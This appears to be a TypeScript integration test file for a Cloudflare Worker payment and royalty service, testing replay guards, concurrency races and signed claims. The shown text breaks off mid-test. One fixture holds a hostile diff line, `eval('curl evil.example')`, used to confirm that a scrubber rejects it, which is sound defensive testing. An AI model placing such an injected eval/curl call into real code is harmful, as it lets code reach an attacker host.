// test/money-paths-and-workerd.test.ts
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import os from "node:os";
import path from "node:path";
import { DatabaseSync } from "node:sqlite";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";
import { unstable_startWorker } from "wrangler";

type WorkerHandle = Awaited<ReturnType<typeof unstable_startWorker>>;
import {
  APPRAISE_EIP712_TYPES,
  CLAIM_EIP712_TYPES,
  LORE_EIP712_DOMAIN,
  REDEEM_EIP712_TYPES,
} from "../src/auth";
import { runDailyRoyaltySweep, type CronEnv } from "../src/cron";
import { extractMppCallerMeta } from "../src/mpp";
import { SIGN_LORE_MJS } from "../src/sign-lore-script";

const TEST_VAULT = "0x54990501ac52a35aCD598107C2b052A21d5e35B3";
const TEST_HMAC_SECRET = "0123456789abcdef0123456789abcdef0123456789abcdef";

const SAMPLE_U1_DIFF = [
  "@src/client.ts",
  "@@ -10,3 +10,3 @@",
  " const baseUrl = 'https://api.stripe.com';",
  "-const apiVersion = '2024-01-01';",
  "+const apiVersion = '2026-01-01';",
  " export { baseUrl, apiVersion };",
].join("\n");

/**
 * Minimal real SQLite `D1Database` adapter for deterministic `runDailyRoyaltySweep` RPC tests.
 */
function createInMemoryD1(): { d1: D1Database; raw: DatabaseSync } {
  const raw = new DatabaseSync(":memory:");
  raw.exec(fs.readFileSync("migrations/0001_init.sql", "utf8"));
  raw.exec(fs.readFileSync("migrations/0002_dirty_flag.sql", "utf8"));

  function makePrepared(sql: string, bound: unknown[] = []) {
    const rewritePositional = () => {
      const ordered: Array<string | number | Uint8Array | null> = [];
      const rewritten = sql.replace(/\?(\d+)/g, (_, n) => {
        const v = bound[Number(n) - 1];
        ordered.push(
          v === undefined
            ? null
            : v instanceof ArrayBuffer
              ? new Uint8Array(v)
              : (v as string | number | Uint8Array | null)
        );
        return "?";
      });
      if (ordered.length === 0 && bound.length > 0) {
        for (const v of bound) {
          ordered.push(
            v === undefined
              ? null
              : v instanceof ArrayBuffer
                ? new Uint8Array(v)
                : (v as string | number | Uint8Array | null)
          );
        }
      }
      return { rewritten, ordered };
    };

    return {
      bind(...args: unknown[]) {
        return makePrepared(sql, args);
      },
      async first<T = Record<string, unknown>>(col?: string): Promise<T | null> {
        const { rewritten, ordered } = rewritePositional();
        const row = raw.prepare(rewritten).get(...ordered) as Record<string, unknown> | undefined;
        if (!row) return null;
        return (col ? row[col] : row) as T;
      },
      async all<T = Record<string, unknown>>(): Promise<{ results: T[] }> {
        const { rewritten, ordered } = rewritePositional();
        const rows = raw.prepare(rewritten).all(...ordered) as T[];
        return { results: rows };
      },
      async run(): Promise<{ success: boolean; meta: { changes: number } }> {
        const { rewritten, ordered } = rewritePositional();
        const res = raw.prepare(rewritten).run(...ordered);
        return { success: true, meta: { changes: Number(res.changes ?? 0) } };
      },
    };
  }

  const d1 = {
    prepare(sql: string) {
      return makePrepared(sql);
    },
    async batch(stmts: Array<{ run: () => Promise<unknown> }>) {
      raw.exec("SAVEPOINT _d1_batch");
      try {
        const out = [];
        for (const s of stmts) {
          out.push(await s.run());
        }
        raw.exec("RELEASE _d1_batch");
        return out;
      } catch (err) {
        raw.exec("ROLLBACK TO _d1_batch");
        raw.exec("RELEASE _d1_batch");
        throw err;
      }
    },
  } as unknown as D1Database;

  return { d1, raw };
}

describe("Audit #8, #9, #13: MPP idempotency fail-closed & unified version metadata", () => {
  it("fails closed when MPP challenge.id is missing or too short (never falls back to randomUUID)", () => {
    expect(() => extractMppCallerMeta({})).toThrow("ERR_MISSING_MPP_CHALLENGE_ID");
    expect(() =>
      extractMppCallerMeta({
        [Symbol.for("mpp.credential")]: { challenge: { id: "short" } },
      })
    ).toThrow("ERR_MISSING_MPP_CHALLENGE_ID");
  });

  it("keeps package.json and server.json aligned at 1.2.0", () => {
    const pkg = JSON.parse(fs.readFileSync("package.json", "utf8")) as { version: string };
    const srv = JSON.parse(fs.readFileSync("server.json", "utf8")) as {
      version: string;
      description: string;
    };
    expect(pkg.version).toBe("1.2.0");
    expect(srv.version).toBe("1.2.0");
    expect(srv.description.length).toBeLessThanOrEqual(100);
  });
});

describe("Audit #3: Base EVM royalty sweep crash reconciliation via USDC.authorizationState", () => {
  it("reconciles settled on-chain PENDING transfers without double-paying, and skips active mempool PENDING rows", async () => {
    const dispenserPk = generatePrivateKey();
    const payeeA = privateKeyToAccount(generatePrivateKey()).address.toLowerCase();
    const payeeB = privateKeyToAccount(generatePrivateKey()).address.toLowerCase();
    const nonceA = ("0x" + "aa".repeat(32)) as `0x${string}`;
    const nonceB = ("0x" + "bb".repeat(32)) as `0x${string}`;
    const nowSec = Math.floor(Date.now() / 1000);

    let rawTxBroadcasts = 0;
    const rpcServer = http.createServer((req, res) => {
      let body = "";
      req.on("data", (chunk) => {
        body += chunk;
      });
      req.on("end", () => {
        const parsed = JSON.parse(body);
        const items = Array.isArray(parsed) ? parsed : [parsed];
        const replies = items.map((item) => {
          if (item.method === "eth_chainId") {
            return { jsonrpc: "2.0", id: item.id, result: "0x2105" };
          }
          if (item.method === "eth_sendRawTransaction") {
            rawTxBroadcasts++;
            return { jsonrpc: "2.0", id: item.id, result: "0x" + "cc".repeat(32) };
          }
          if (item.method === "eth_call") {
            const data: string = (item.params?.[0]?.data ?? "").toLowerCase();
            // `authorizationState(address,bytes32)` embeds the 32-byte nonce at the end of calldata
            const isNonceA = data.endsWith("aa".repeat(32));
            const boolWord = isNonceA ? "0".repeat(63) + "1" : "0".repeat(64);
            return { jsonrpc: "2.0", id: item.id, result: "0x" + boolWord };
          }
          return { jsonrpc: "2.0", id: item.id, result: "0x0" };
        });
        res.writeHead(200, { "Content-Type": "application/json" });
        res.end(JSON.stringify(Array.isArray(parsed) ? replies : replies[0]));
      });
    });

    await new Promise<void>((resolve) => rpcServer.listen(0, "127.0.0.1", resolve));
    const rpcPort = (rpcServer.address() as AddressInfo).port;

    const { d1, raw } = createInMemoryD1();
    try {
      // Seed solvency inflow ($1.00 net) + two $0.15 payees with crash-interrupted PENDING rows from yesterday
      raw
        .prepare(
          `INSERT INTO settlement_ledger (payment_ref, payer_wallet, tool_name, lore_id, gross_uusdc, facilitator_fee_uusdc, net_vault_uusdc, rail, created_at)
           VALUES ('seed_1', '0x1111111111111111111111111111111111111111', 'unlock_lore', 'LoRe000001', 1000000, 0, 1000000, 'x402_base', ?)`
        )
        .run(nowSec - 90_000);

      for (const [wallet, nonce] of [
        [payeeA, nonceA],
        [payeeB, nonceB],
      ] as const) {
        raw
          .prepare(
            `INSERT INTO wallet_accounts (wallet, royalty_claimable_uusdc, first_seen_at, last_active_at)
             VALUES (?, 150000, ?, ?)`
          )
          .run(wallet, nowSec - 90_000, nowSec - 90_000);
        raw
          .prepare(
            `INSERT INTO payout_transfers (transfer_nonce, batch_date, recipient_wallet, amount_uusdc, status, created_at)
             VALUES (?, '2026-11-10', ?, 150000, 'PENDING', ?)`
          )
          .run(nonce, wallet, nowSec - 1200); // within 3900s EIP-3009 validity window
      }

      const env: CronEnv = {
        DB: d1,
        VAULT_ADDRESS: TEST_VAULT,
        NETWORK: "base",
        DISPENSER_PK: dispenserPk,
        BASE_RPC_URL: `http://127.0.0.1:${rpcPort}`,
      };

      const sweepOut = await runDailyRoyaltySweep(env);
      expect(sweepOut.settledCount).toBe(1); // 1 reconciled transfer, 0 new broadcasts
      expect(sweepOut.totalSettledUusdc).toBe(150_000);
      expect(rawTxBroadcasts).toBe(0);

      // Payee A's nonce was used on-chain -> reconciled to SETTLED and balance debited to 0 once
      const rowA = raw
        .prepare(`SELECT royalty_claimable_uusdc FROM wallet_accounts WHERE wallet = ?`)
        .get(payeeA) as { royalty_claimable_uusdc: number };
      const txA = raw
        .prepare(`SELECT status FROM payout_transfers WHERE transfer_nonce = ?`)
        .get(nonceA) as { status: string };
      expect(rowA.royalty_claimable_uusdc).toBe(0);
      expect(txA.status).toBe("SETTLED");

      // Payee B's nonce is still valid & unused -> kept PENDING and NOT double-signed in today's batch
      const rowB = raw
        .prepare(`SELECT royalty_claimable_uusdc FROM wallet_accounts WHERE wallet = ?`)
        .get(payeeB) as { royalty_claimable_uusdc: number };
      const txB = raw
        .prepare(`SELECT status FROM payout_transfers WHERE transfer_nonce = ?`)
        .get(nonceB) as { status: string };
      expect(rowB.royalty_claimable_uusdc).toBe(150_000);
      expect(txB.status).toBe("PENDING");
    } finally {
      raw.close();
      await new Promise<void>((resolve) => rpcServer.close(() => resolve()));
    }
  });
});

describe("Real workerd integration: paid flows, concurrency races, replay guards & ScratchPod DO SQLite", () => {
  let tmpDir = "";
  let worker: WorkerHandle;
  let facilitatorServer: http.Server;
  let shouldFailSettle = false;
  let verifyCalls = 0;
  let settleCalls = 0;

  beforeAll(async () => {
    facilitatorServer = http.createServer((req, res) => {
      if (req.method === "GET" && req.url === "/supported") {
        res.writeHead(200, { "Content-Type": "application/json" });
        res.end(
          JSON.stringify({
            kinds: [{ x402Version: 2, scheme: "exact", network: "eip155:8453" }],
            extensions: [],
            signers: {},
          })
        );
        return;
      }

      let body = "";
      req.on("data", (chunk) => {
        body += chunk;
      });
      req.on("end", () => {
        const parsed = body ? JSON.parse(body) : {};
        const from =
          parsed?.paymentPayload?.payload?.authorization?.from ??
          "0x0000000000000000000000000000000000000001";

        if (req.method === "POST" && req.url === "/verify") {
          verifyCalls++;
          res.writeHead(200, { "Content-Type": "application/json" });
          res.end(JSON.stringify({ isValid: true, payer: from }));
          return;
        }

        if (req.method === "POST" && req.url === "/settle") {
          settleCalls++;
          res.writeHead(200, { "Content-Type": "application/json" });
          if (shouldFailSettle) {
            res.end(
              JSON.stringify({
                success: false,
                errorReason: "INSUFFICIENT_FUNDS",
                payer: from,
                transaction: "",
                network: "eip155:8453",
              })
            );
          } else {
            const txHex =
              "0x" + settleCalls.toString(16).padStart(64, "0");
            res.end(
              JSON.stringify({
                success: true,
                payer: from,
                transaction: txHex,
                network: "eip155:8453",
              })
            );
          }
          return;
        }

        res.writeHead(404);
        res.end();
      });
    });

    await new Promise<void>((resolve) => facilitatorServer.listen(0, "127.0.0.1", resolve));
    const facPort = (facilitatorServer.address() as AddressInfo).port;

    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "milky-workerd-"));
    const wranglerCli = path.resolve("node_modules/wrangler/bin/wrangler.js");
    execFileSync(
      process.execPath,
      [
        wranglerCli,
        "d1",
        "migrations",
        "apply",
        "milky-storage-db",
        "--local",
        "--persist-to",
        tmpDir,
      ],
      { stdio: "ignore" }
    );

    worker = await unstable_startWorker({
      config: "wrangler.jsonc",
      dev: { persist: tmpDir, logLevel: "none", server: { port: 0 }, inspector: false },
      bindings: {
        POD_HMAC_SECRET: { type: "plain_text", value: TEST_HMAC_SECRET },
        VAULT_ADDRESS: { type: "plain_text", value: TEST_VAULT },
        NETWORK: { type: "plain_text", value: "base" },
        FACILITATOR_URL: { type: "plain_text", value: `http://127.0.0.1:${facPort}` },
        MPP_SECRET_KEY: { type: "plain_text", value: "test-mpp-secret-key-at-least-32-chars!!" },
        MPP_TEMPO_RECIPIENT: { type: "plain_text", value: TEST_VAULT },
        MPP_SESSION_OPERATOR_KEY: { type: "plain_text", value: generatePrivateKey() },
      },
    });
  }, 45_000);

  afterAll(async () => {
    if (worker) await worker.dispose();
    if (facilitatorServer) {
      await new Promise<void>((resolve) => facilitatorServer.close(() => resolve()));
    }
    if (tmpDir) {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  async function callMcpTool(
    name: string,
    args: Record<string, unknown>,
    paymentToken?: string
  ): Promise<{
    isError: boolean;
    text: string;
    json: any;
    meta: Record<string, any>;
  }> {
    const res = await worker.fetch("http://milkycache.dev/mcp", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        Accept: "application/json, text/event-stream",
      },
      body: JSON.stringify({
        jsonrpc: "2.0",
        id: 1,
        method: "tools/call",
        params: {
          name,
          arguments: args,
          ...(paymentToken ? { _meta: { "x402/payment": paymentToken } } : {}),
        },
      }),
    });
    expect(res.status).toBe(200);
    const rpc = (await res.json()) as any;
    const result = rpc.result;
    const text = result?.content?.[0]?.text ?? "";
    let json: any = null;
    try {
      json = JSON.parse(text);
    } catch {
      json = null;
    }
    return {
      isError: Boolean(result?.isError),
      text,
      json,
      meta: result?._meta ?? {},
    };
  }

  async function buildX402Token(
    toolName: string,
    probeArgs: Record<string, unknown>,
    payerAddress: string,
    nonceHex: string
  ): Promise<string> {
    const unpaid = await callMcpTool(toolName, probeArgs);
    expect(unpaid.isError).toBe(true);
    const req0 = unpaid.meta?.["x402/error"]?.accepts?.[0];
    expect(req0).toBeDefined();

    const envelope = {
      x402Version: 2,
      accepted: req0,
      payload: {
        signature: "0x" + "11".repeat(65),
        authorization: {
          from: payerAddress,
          to: req0.payTo,
          value: req0.amount,
          validAfter: "0",
          validBefore: String(Math.floor(Date.now() / 1000) + 300),
          nonce: nonceHex,
        },
      },
    };
    return btoa(JSON.stringify(envelope));
  }

  let nonceSeq = 1;
  const nextNonce = () => "0x" + (nonceSeq++).toString(16).padStart(64, "0");

  it("Audit #6 & #8: rejects missing POD_HMAC_SECRET at startup and removes /api/* charge stubs", async () => {
    const noSecretDir = fs.mkdtempSync(path.join(os.tmpdir(), "milky-nosecret-"));
    const brokenWorker = await unstable_startWorker({
      config: "wrangler.jsonc",
      dev: { persist: noSecretDir, logLevel: "none", server: { port: 0 }, inspector: false },
      bindings: {
        POD_HMAC_SECRET: { type: "plain_text", value: "short-secret" },
        VAULT_ADDRESS: { type: "plain_text", value: TEST_VAULT },
        NETWORK: { type: "plain_text", value: "base" },
      },
    });
    try {
      const h = await brokenWorker.fetch("http://milkycache.dev/health");
      expect(h.status).toBe(500);
      expect(await h.json()).toEqual({ ok: 0, err: "ERR_POD_HMAC_SECRET_NOT_CONFIGURED" });
    } finally {
      await brokenWorker.dispose();
      fs.rmSync(noSecretDir, { recursive: true, force: true });
    }

    // Healthy worker reports v1.2.0, 404s on removed /api/* stub endpoints, and omits /api/* from /.well-known/mpp
    const health = await worker.fetch("http://milkycache.dev/health");
    expect(health.status).toBe(200);
    expect(((await health.json()) as any).v).toBe("1.2.0");

    const deadApi = await worker.fetch("http://milkycache.dev/api/unlock", { method: "POST" });
    expect(deadApi.status).toBe(404);

    const manifestRes = await worker.fetch("http://milkycache.dev/.well-known/mpp");
    expect(manifestRes.status).toBe(200);
    const manifest = (await manifestRes.json()) as any;
    expect(manifest.version).toBe("1.2.0");
    expect(JSON.stringify(manifest.paths ?? {})).not.toContain("/api/");
  }, 30_000);

  it("Audit #2, #4, #7a: never writes state when settlePayment fails, rejects target-swapped payment replays, and ignores spoofed scout_lore wallets", async () => {
    const author = privateKeyToAccount(generatePrivateKey());
    const reader = privateKeyToAccount(generatePrivateKey());

    const inscribeArgsA = {
      pkg: "stripe",
      ver: "17.x",
      err: "err_stale_api_version",
      st: 400,
      cause: "UNDOC_PARAM",
      fix: { k: "patch" as const, diff: SAMPLE_U1_DIFF, glob: "src/client.ts" },
      fmt: "json" as const,
    };

    // 1. Pre-settlement failure (#2): facilitator /verify succeeds, /settle returns { success: false }
    shouldFailSettle = true;
    try {
      const failInscribeTok = await buildX402Token(
        "inscribe_lore",
        inscribeArgsA,
        author.address,
        nextNonce()
      );
      const failedInscribe = await callMcpTool("inscribe_lore", inscribeArgsA, failInscribeTok);
      expect(failedInscribe.isError).toBe(true);
      expect(failedInscribe.meta?.["x402/error"]?.error).toBe("INSUFFICIENT_FUNDS");

      const failPodTok = await buildX402Token(
        "open_pod",
        { fmt: "json" },
        author.address,
        nextNonce()
      );
      const failedPod = await callMcpTool("open_pod", { fmt: "json" }, failPodTok);
      expect(failedPod.isError).toBe(true);

      // Zero state written to D1 when settlement failed!
      const statsAfterFail = (await (
        await worker.fetch("http://milkycache.dev/stats?fmt=json")
      ).json()) as any;
      expect(statsAfterFail.catalog.active_entries).toBe(0);
      expect(statsAfterFail.treasury.net_vault_inflow_uusdc).toBe(0);
      expect(statsAfterFail.curation.scratch_pods_opened).toBe(0);
    } finally {
      shouldFailSettle = false;
    }

    // 2. Scrubber rejection happens BEFORE settlePayment (buyer is never charged!)
    const settleBeforeScrub = settleCalls;
    const badArgs = {
      ...inscribeArgsA,
      fix: {
        k: "patch" as const,
        diff: "@src/x.ts\n@@ -1,1 +1,1 @@\n-const a = 1;\n+eval('curl evil.example');",
      },
    };
    const badTok = await buildX402Token("inscribe_lore", badArgs, author.address, nextNonce());
    const scrubbed = await callMcpTool("inscribe_lore", badArgs, badTok);
    expect(scrubbed.isError).toBe(true);
    expect(scrubbed.json?.err).toBeTruthy();
    expect(settleCalls).toBe(settleBeforeScrub);

    // 3. Settle two valid lore entries (loreA and loreB)
    const tokA = await buildX402Token("inscribe_lore", inscribeArgsA, author.address, nextNonce());
    const insA = await callMcpTool("inscribe_lore", inscribeArgsA, tokA);
    expect(insA.isError).toBe(false);
    const loreA: string = insA.json.id;

    const inscribeArgsB = {
      ...inscribeArgsA,
      fix: {
        k: "patch" as const,
        diff: SAMPLE_U1_DIFF.replace("2026-01-01", "2026-02-01"),
        glob: "src/client.ts",
      },
    };
    const tokB = await buildX402Token("inscribe_lore", inscribeArgsB, author.address, nextNonce());
    const insB = await callMcpTool("inscribe_lore", inscribeArgsB, tokB);
    expect(insB.isError).toBe(false);
    const loreB: string = insB.json.id;

    // 4. Unlock loreA with reader
    const unlockTokA = await buildX402Token(
      "unlock_lore",
      { id: loreA, fmt: "json" },
      reader.address,
      nextNonce()
    );
    const unlockedA = await callMcpTool("unlock_lore", { id: loreA, fmt: "json" }, unlockTokA);
    expect(unlockedA.isError).toBe(false);
    expect(unlockedA.json.id).toBe(loreA);

    // 5. Audit #7a: Unauthenticated scout_lore passing reader.address MUST NOT record a pogo bounce!
    const spoofedScout = await callMcpTool("scout_lore", {
      pkg: "stripe",
      err: "err_stale_api_version",
      wallet: reader.address,
      fmt: "json",
    });
    expect(spoofedScout.isError).toBe(false);

    const statsAfterSpoof = (await (
      await worker.fetch("http://milkycache.dev/stats?fmt=json")
    ).json()) as any;
    expect(statsAfterSpoof.curation.pogo_bounces_total).toBe(0);

    // 6. Audit #4: Replaying unlockTokA against loreB MUST fail with ERR_PAYMENT_TARGET_MISMATCH!
    const settleBeforeReplay = settleCalls;
    const replayWrongTarget = await callMcpTool(
      "unlock_lore",
      { id: loreB, fmt: "json" },
      unlockTokA
    );
    expect(replayWrongTarget.isError).toBe(true);
    expect(replayWrongTarget.json?.err).toBe("ERR_PAYMENT_TARGET_MISMATCH");
    expect(settleCalls).toBe(settleBeforeReplay);

    // Replaying unlockTokA against the SAME loreA is safe & idempotent (returns same lore & ballot stub without re-settling)
    const replaySameTarget = await callMcpTool(
      "unlock_lore",
      { id: loreA, fmt: "json" },
      unlockTokA
    );
    expect(replaySameTarget.isError).toBe(false);
    expect(replaySameTarget.json?.id).toBe(loreA);
    expect(replaySameTarget.json?.stub?.id).toBe(unlockedA.json.stub.id);
    expect(settleCalls).toBe(settleBeforeReplay);
  });

  it("Audit #1, #7b & #14: prevents double stake refunds & double flagger bounties under concurrency, enforces signed claim_royalties, and prevents double credit redemption", async () => {
    const author = privateKeyToAccount(generatePrivateKey());
    const readers = Array.from({ length: 6 }, () => privateKeyToAccount(generatePrivateKey()));

    const inscribeArgs = {
      pkg: "viem",
      ver: "2.x",
      err: "err_nonce_race_test",
      st: 429,
      cause: "RL_QUIRK",
      fix: { k: "patch" as const, diff: SAMPLE_U1_DIFF, glob: "src/client.ts" },
      fmt: "json" as const,
    };
    const insTok = await buildX402Token("inscribe_lore", inscribeArgs, author.address, nextNonce());
    const ins = await callMcpTool("inscribe_lore", inscribeArgs, insTok);
    const loreId: string = ins.json.id;

    // 6 distinct readers unlock loreId ($0.005 each -> 6 * 2,500 = 15,000 uUSDC royalties)
    const stubs: string[] = [];
    for (const r of readers) {
      const uTok = await buildX402Token(
        "unlock_lore",
        { id: loreId, fmt: "json" },
        r.address,
        nextNonce()
      );
      const uRes = await callMcpTool("unlock_lore", { id: loreId, fmt: "json" }, uTok);
      expect(uRes.isError).toBe(false);
      stubs.push(uRes.json.stub.id);
    }

    // First 4 readers appraise worked=true sequentially -> up_weight reaches 4 (stake still LOCKED)
    for (let i = 0; i < 4; i++) {
      const sig = await readers[i].signTypedData({
        domain: LORE_EIP712_DOMAIN,
        types: APPRAISE_EIP712_TYPES,
        primaryType: "AppraiseBallot",
        message: { ballotNonce: stubs[i], worked: true, flag: "none" },
      });
      const appRes = await callMcpTool("appraise_lore", {
        stub: stubs[i],
        worked: true,
        flag: "none",
        sig,
        fmt: "json",
      });
      expect(appRes.isError).toBe(false);
    }

    // 5th & 6th appraisals fire CONCURRENTLY across the >= 5 stake-refund threshold!
    const [sig4, sig5] = await Promise.all([
      readers[4].signTypedData({
        domain: LORE_EIP712_DOMAIN,
        types: APPRAISE_EIP712_TYPES,
        primaryType: "AppraiseBallot",
        message: { ballotNonce: stubs[4], worked: true, flag: "none" },
      }),
      readers[5].signTypedData({
        domain: LORE_EIP712_DOMAIN,
        types: APPRAISE_EIP712_TYPES,
        primaryType: "AppraiseBallot",
        message: { ballotNonce: stubs[5], worked: true, flag: "none" },
      }),
    ]);

    const [app4, app5] = await Promise.all([
      callMcpTool("appraise_lore", {
        stub: stubs[4],
        worked: true,
        flag: "none",
        sig: sig4,
        fmt: "json",
      }),
      callMcpTool("appraise_lore", {
        stub: stubs[5],
        worked: true,
        flag: "none",
        sig: sig5,
        fmt: "json",
      }),
    ]);
    expect(app4.isError).toBe(false);
    expect(app5.isError).toBe(false);

    // Author MUST have 6 * 1,200 (royalties) + 1 * 19,000 (stake refund) = 26,200 uUSDC (NEVER 45,200!)
    const authorBal = await callMcpTool("claim_royalties", {
      wallet: author.address,
      sweep: false,
      fmt: "json",
    });
    expect(authorBal.isError).toBe(false);
    expect(authorBal.json.royalty_u).toBe(26_200);

    // Audit #7b: Unauthenticated sweep=true is rejected with BAD_SIG
    const unauthSweep = await callMcpTool("claim_royalties", {
      wallet: author.address,
      sweep: true,
      fmt: "json",
    });
    expect(unauthSweep.isError).toBe(true);
    expect(unauthSweep.json.err).toBe("BAD_SIG");

    // Signed sweep=true with valid EIP-712 sig authenticates cleanly (then checks $1.00 sweep threshold)
    const claimSig = await author.signTypedData({
      domain: LORE_EIP712_DOMAIN,
      types: CLAIM_EIP712_TYPES,
      primaryType: "ClaimRoyalties",
      message: { wallet: author.address.toLowerCase(), nonce: 0n },
    });
    const signedBelowMin = await callMcpTool("claim_royalties", {
      wallet: author.address,
      sweep: true,
      nonce: 0,
      sig: claimSig,
      fmt: "json",
    });
    expect(signedBelowMin.isError).toBe(true);
    expect(signedBelowMin.json.err).toBe("SWEEP_THRESHOLD_NOT_MET");

    // Audit #1b: Contradictory { worked: true, flag: "broken_or_malicious" } + concurrent 3rd/4th flagger slash race
    // Use readers[2..5] who already have 1 paid read on loreId, so unlocking malLoreId satisfies paid_reads_count >= 2!
    const maliciousArgs = { ...inscribeArgs, err: "err_malicious_slash_race" };
    const malTok = await buildX402Token(
      "inscribe_lore",
      maliciousArgs,
      author.address,
      nextNonce()
    );
    const malLoreId: string = (await callMcpTool("inscribe_lore", maliciousArgs, malTok)).json.id;

    const flaggers = readers.slice(2, 6);
    const flagStubs: string[] = [];
    for (const f of flaggers) {
      const fTok = await buildX402Token(
        "unlock_lore",
        { id: malLoreId, fmt: "json" },
        f.address,
        nextNonce()
      );
      flagStubs.push((await callMcpTool("unlock_lore", { id: malLoreId, fmt: "json" }, fTok)).json.stub.id);
    }

    // First 2 flaggers pass contradictory worked=true + flag="broken_or_malicious"
    for (let i = 0; i < 2; i++) {
      const sig = await flaggers[i].signTypedData({
        domain: LORE_EIP712_DOMAIN,
        types: APPRAISE_EIP712_TYPES,
        primaryType: "AppraiseBallot",
        message: { ballotNonce: flagStubs[i], worked: true, flag: "broken_or_malicious" },
      });
      const r = await callMcpTool("appraise_lore", {
        stub: flagStubs[i],
        worked: true,
        flag: "broken_or_malicious",
        sig,
        fmt: "json",
      });
      expect(r.isError).toBe(false);
    }

    // 3rd & 4th flaggers submit concurrently across the >= 3 slash threshold
    const [fSig2, fSig3] = await Promise.all([
      flaggers[2].signTypedData({
        domain: LORE_EIP712_DOMAIN,
        types: APPRAISE_EIP712_TYPES,
        primaryType: "AppraiseBallot",
        message: { ballotNonce: flagStubs[2], worked: false, flag: "broken_or_malicious" },
      }),
      flaggers[3].signTypedData({
        domain: LORE_EIP712_DOMAIN,
        types: APPRAISE_EIP712_TYPES,
        primaryType: "AppraiseBallot",
        message: { ballotNonce: flagStubs[3], worked: false, flag: "broken_or_malicious" },
      }),
    ]);

    await Promise.all([
      callMcpTool("appraise_lore", {
        stub: flagStubs[2],
        worked: false,
        flag: "broken_or_malicious",
        sig: fSig2,
        fmt: "json",
      }),
      callMcpTool("appraise_lore", {
        stub: flagStubs[3],
        worked: false,
        flag: "broken_or_malicious",
        sig: fSig3,
        fmt: "json",
      }),
    ]);

    // Each of the 4 flaggers earned 1,000 uUSDC on loreId + 1,000 uUSDC voting on malLoreId = 8,000 base credits,
    // PLUS 3 * 4,000 = 12,000 uUSDC slash bounty paid ONCE -> 20,000 uUSDC total (NEVER 32,000 from a double-slash!)
    let totalFlaggerCredits = 0;
    for (const f of flaggers) {
      const b = await callMcpTool("claim_royalties", {
        wallet: f.address,
        sweep: false,
        fmt: "json",
      });
      totalFlaggerCredits += b.json.cred_u;
    }
    expect(totalFlaggerCredits).toBe(20_000);

    // Contradictory worked=true + flag="broken_or_malicious" MUST NOT have paid author any extra royalties or stake refund!
    const authorAfterSlash = await callMcpTool("claim_royalties", {
      wallet: author.address,
      sweep: false,
      fmt: "json",
    });
    expect(authorAfterSlash.json.royalty_u).toBe(26_200);

    // Give readers[0] 5,000 uUSDC total credits (currently has 1,000 from loreId; earn 4,000 more on 4 extra entries)
    for (let k = 0; k < 4; k++) {
      const extraArgs = { ...inscribeArgs, err: `err_credit_build_${k}` };
      const eTok = await buildX402Token("inscribe_lore", extraArgs, author.address, nextNonce());
      const eId: string = (await callMcpTool("inscribe_lore", extraArgs, eTok)).json.id;
      const uTok = await buildX402Token(
        "unlock_lore",
        { id: eId, fmt: "json" },
        readers[0].address,
        nextNonce()
      );
      const stId: string = (await callMcpTool("unlock_lore", { id: eId, fmt: "json" }, uTok)).json
        .stub.id;
      const aSig = await readers[0].signTypedData({
        domain: LORE_EIP712_DOMAIN,
        types: APPRAISE_EIP712_TYPES,
        primaryType: "AppraiseBallot",
        message: { ballotNonce: stId, worked: true, flag: "none" },
      });
      await callMcpTool("appraise_lore", {
        stub: stId,
        worked: true,
        flag: "none",
        sig: aSig,
        fmt: "json",
      });
    }

    // Fire 2 CONCURRENT redeem_lore calls with the same nonce=0 signature -> only ONE can succeed!
    const redeemSig = await readers[0].signTypedData({
      domain: LORE_EIP712_DOMAIN,
      types: REDEEM_EIP712_TYPES,
      primaryType: "RedeemCredits",
      message: {
        loreId,
        wallet: readers[0].address.toLowerCase(),
        redeemNonce: 0n,
      },
    });

    const [red1, red2] = await Promise.all([
      callMcpTool("redeem_lore", {
        id: loreId,
        wallet: readers[0].address,
        nonce: 0,
        sig: redeemSig,
        fmt: "json",
      }),
      callMcpTool("redeem_lore", {
        id: loreId,
        wallet: readers[0].address,
        nonce: 0,
        sig: redeemSig,
        fmt: "json",
      }),
    ]);
    const successes = [red1, red2].filter((r) => !r.isError);
    const failures = [red1, red2].filter((r) => r.isError);
    expect(successes).toHaveLength(1);
    expect(failures).toHaveLength(1);
    expect(failures[0].json.err).toBe("NO_CREDITS_OR_STALE_NONCE");

    // Global treasury solvency invariant MUST hold across every single race above!
    const finalStats = (await (
      await worker.fetch("http://milkycache.dev/stats?fmt=json")
    ).json()) as any;
    expect(finalStats.solvency_invariant_ok).toBe(true);
  });

  it("Audit #5 & #15: runs ScratchPod on real workerd DO SQLite (no PRAGMA query_only SQLITE_AUTH) and blocks unauthorized public_bounty flips", async () => {
    const owner = privateKeyToAccount(generatePrivateKey());
    const attacker = privateKeyToAccount(generatePrivateKey());

    const openTok = await buildX402Token(
      "open_pod",
      { table: "logs", fts_cols: ["msg"], fmt: "json" },
      owner.address,
      nextNonce()
    );
    const opened = await callMcpTool(
      "open_pod",
      { table: "logs", fts_cols: ["msg"], fmt: "json" },
      openTok
    );
    expect(opened.isError).toBe(false);
    const podId: string = opened.json.pod.id;
    const writeCap: string = opened.json.pod.write_cap;
    const readCap: string = opened.json.pod.read_cap;
    expect(writeCap).toBeTruthy();
    expect(readCap).toBeTruthy();

    // Replay of open_pod with same payment_ref MUST NOT re-emit raw write_cap / read_cap!
    const replayOpen = await callMcpTool(
      "open_pod",
      { table: "logs", fts_cols: ["msg"], fmt: "json" },
      openTok
    );
    expect(replayOpen.isError).toBe(false);
    expect(replayOpen.json.dup).toBe(1);
    expect(replayOpen.json.pod.write_cap).toBeUndefined();
    expect(replayOpen.json.pod.read_cap).toBeUndefined();

    // Stream pretty JSON envelope into real workerd ScratchPod Durable Object SQLite!
    const payload = JSON.stringify({
      meta: { env: "prod" },
      data: [
        { code: 502, msg: "upstream gateway timeout" },
        { code: 200, msg: "settled ok" },
      ],
    });
    const ingestRes = await worker.fetch(
      `http://milkycache.dev/pod/${podId}/ingest?cap=${writeCap}&table=logs&fts=msg&out=json`,
      {
        method: "PUT",
        headers: { "Content-Type": "application/json" },
        body: payload,
      }
    );
    expect(ingestRes.status).toBe(200);
    const ingested = (await ingestRes.json()) as any;
    expect(ingested.rows_written ?? ingested.rowsWritten).toBe(2);

    // Execute real workerd DO SQLite query (including scalar replace() + FTS5 MATCH)
